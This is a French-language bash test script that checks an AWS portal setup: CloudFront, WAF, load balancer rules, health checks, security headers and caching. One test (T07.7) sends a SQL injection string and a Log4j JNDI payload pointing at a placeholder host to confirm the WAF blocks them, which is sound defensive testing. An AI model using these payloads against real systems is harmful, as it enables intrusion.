#!/usr/bin/env bash
# Sprints 09 et 11 : CloudFront (HTTPS) → WAF → ALB (HTTP, CloudFront seul, en-tête secret) → web-01 / web-02
source "$(dirname "$0")/lib.sh"
ALB=$(sortie portail AlbArn); DNS=$(sortie portail AlbDns); CF=$(sortie portail CloudFrontDomaine)
verifie T07.1 "ALB actif, public, sur les 2 sous-réseaux publics, en-têtes invalides rejetés" "active internet-facing 2 true" \
  "$(aws elbv2 describe-load-balancers --load-balancer-arns "$ALB" --query 'LoadBalancers[0].[State.Code, Scheme, length(AvailabilityZones)]' --output text | tr '\t' ' ') $(aws elbv2 describe-load-balancer-attributes --load-balancer-arn "$ALB" --query "Attributes[?Key=='routing.http.drop_invalid_header_fields.enabled'].Value | [0]" --output text)"
TG=$(sortie portail GroupeWebArn); SAIN=""
for _ in $(seq 1 30); do   # contrôles de santé : 2 réussites à 5 s d'intervalle après l'enregistrement
  SAIN=$(aws elbv2 describe-target-health --target-group-arn "$TG" --output json | jq -r '[.TargetHealthDescriptions[].TargetHealth.State] | sort | join(" ")')
  [ "$SAIN" = "healthy healthy" ] && break; sleep 10; done
verifie T07.2 "web-01 et web-02 en bonne santé derrière l'ALB (/sante)" "healthy healthy" "$SAIN"
# règles de l'écouteur : priorité, conditions et groupe cible (nom seul, jamais l'ARN)
REGLES=$(aws elbv2 describe-rules --listener-arn "$(aws elbv2 describe-listeners --load-balancer-arn "$ALB" --query 'Listeners[0].ListenerArn' --output text)" --output json \
  | jq -r '[.Rules[] | if .IsDefault then "défaut:\(.Actions[0].FixedResponseConfig.StatusCode)" else
      "\(.Priority):\([.Conditions[] | .PathPatternConfig.Values[0] // .HttpHeaderConfig.HttpHeaderName] | sort | join("+"))>\(.Actions[0].TargetGroupArn | split("/")[1])" end] | sort | join(" ")')
verifie T07.3 "Écouteur : /api/* → tg-app (priorité 10), reste → tg-web, 403 sans l'en-tête secret" \
  "10:/api/*+X-Origin-Verify>tg-app-${ENV}-TM 20:X-Origin-Verify>tg-web-${ENV}-TM défaut:403" "$REGLES"
code() { curl -s -o /dev/null -m 10 -w '%{http_code}' "$@" || true; }
verifie T07.4 "Mesure : accès direct à l'ALB depuis Internet refusé (CloudFront seul)" "000" "$(code "http://${DNS}/sante")"
C=""; for _ in $(seq 1 30); do C=$(code "https://${CF}/sante"); [ "$C" = 200 ] && break; sleep 10; done
verifie T07.5 "Mesure : portail servi en HTTPS par CloudFront, HTTP redirigé" "200 301" "$C $(code "http://${CF}/sante")"
NOMS=$(for _ in $(seq 1 20); do curl -s -m 10 "https://${CF}/" | grep -o "web-0[12]-${ENV}-TM"; done | sort -u | tr '\n' ' ' | sed 's/ $//')
verifie T07.6 "Mesure : répartition de 20 requêtes entre les deux serveurs web" "web-01-${ENV}-TM web-02-${ENV}-TM" "$NOMS"
verifie T07.7 "Mesure : WAF bloque une injection SQL et une attaque Log4j (JNDI)" "403 403" \
  "$(code "https://${CF}/?id=1%27%20OR%20%271%27%3D%271") $(code -H 'User-Agent: ${jndi:ldap://exemple.invalid/a}' "https://${CF}/")"
ENT=$(curl -sI -m 10 "https://${CF}/")
verifie T07.8 "En-têtes de sécurité HTTPS (HSTS) ajoutés par CloudFront" "1" "$(grep -ci '^strict-transport-security' <<<"$ENT")"
# CSP (ZAP #4 : seule alerte moyenne) ; la page n'a ni script ni style en ligne
verifie T07.14 "En-tête Content-Security-Policy restrictif (default-src 'none', aucun cadre)" "default-src 'none' frame-ancestors 'none'" \
  "$(grep -i '^content-security-policy:' <<<"$ENT" | grep -o "default-src 'none'\|frame-ancestors 'none'" | tr '\n' ' ' | sed 's/ $//')"
WAF=$(aws wafv2 get-web-acl-for-resource --resource-arn "$ALB" --output json)
verifie T07.9 "WAF associé à l'ALB : limite de débit et 3 groupes de règles gérées" "waf-portail-${ENV}-TM 4" \
  "$(jq -r '"\(.WebACL.Name) \(.WebACL.Rules | length)"' <<<"$WAF")"
verifie T07.10 "Journaux du WAF dans CloudWatch Logs (en-tête secret masqué)" "aws-waf-logs-satom-${ENV}-portail-TM x-origin-verify" \
  "$(aws wafv2 get-logging-configuration --resource-arn "$(jq -r .WebACL.ARN <<<"$WAF")" --output json \
     | jq -r '"\(.LoggingConfiguration.LogDestinationConfigs[0] | split(":log-group:")[1]) \(.LoggingConfiguration.RedactedFields[0].SingleHeader.Name)"')"
verifie T07.11 "Mesure : /api/* servi par app-01 au travers de CloudFront et de l'ALB" "ok" \
  "$(curl -s -m 10 "https://${CF}/api/sante" | jq -r '.etat // empty' 2>/dev/null)"
# cache : 20 requêtes sur une ressource statique ; la première est un « Miss », les suivantes doivent être des « Hit »
HIT=0; for _ in $(seq 1 20); do curl -sI -m 10 "https://${CF}/static/style.css" | grep -qi '^x-cache: Hit from cloudfront' && HIT=$((HIT + 1)); done
echo "x-cache Hit sur ${HIT}/20 requêtes ($((HIT * 5)) %)" > "$RAISON_FICHIER"
verifie T07.12 "Mesure : taux de cache des ressources statiques ≥ 80 % (en-tête x-cache)" "≥ 80 %" "$([ $((HIT * 5)) -ge 80 ] && echo '≥ 80 %' || echo "$((HIT * 5)) %")"
# contrôles de santé rapides (preuve panne-cible) : intervalle 5 s, délai 4 s, 2 échecs, sur les deux groupes cibles
HC=$(aws elbv2 describe-target-groups --target-group-arns "$TG" "$(sortie portail GroupeAppArn)" --output json \
  | jq -r '[.TargetGroups[] | "\(.TargetGroupName | split("-")[1]):\(.HealthCheckIntervalSeconds)/\(.HealthCheckTimeoutSeconds)/\(.UnhealthyThresholdCount)"] | sort | join(" ")')
verifie T07.13 "Contrôles de santé rapides : 5 s, délai 4 s, cible retirée après 2 échecs (tg-web, tg-app)" "app:5/4/2 web:5/4/2" "$HC"
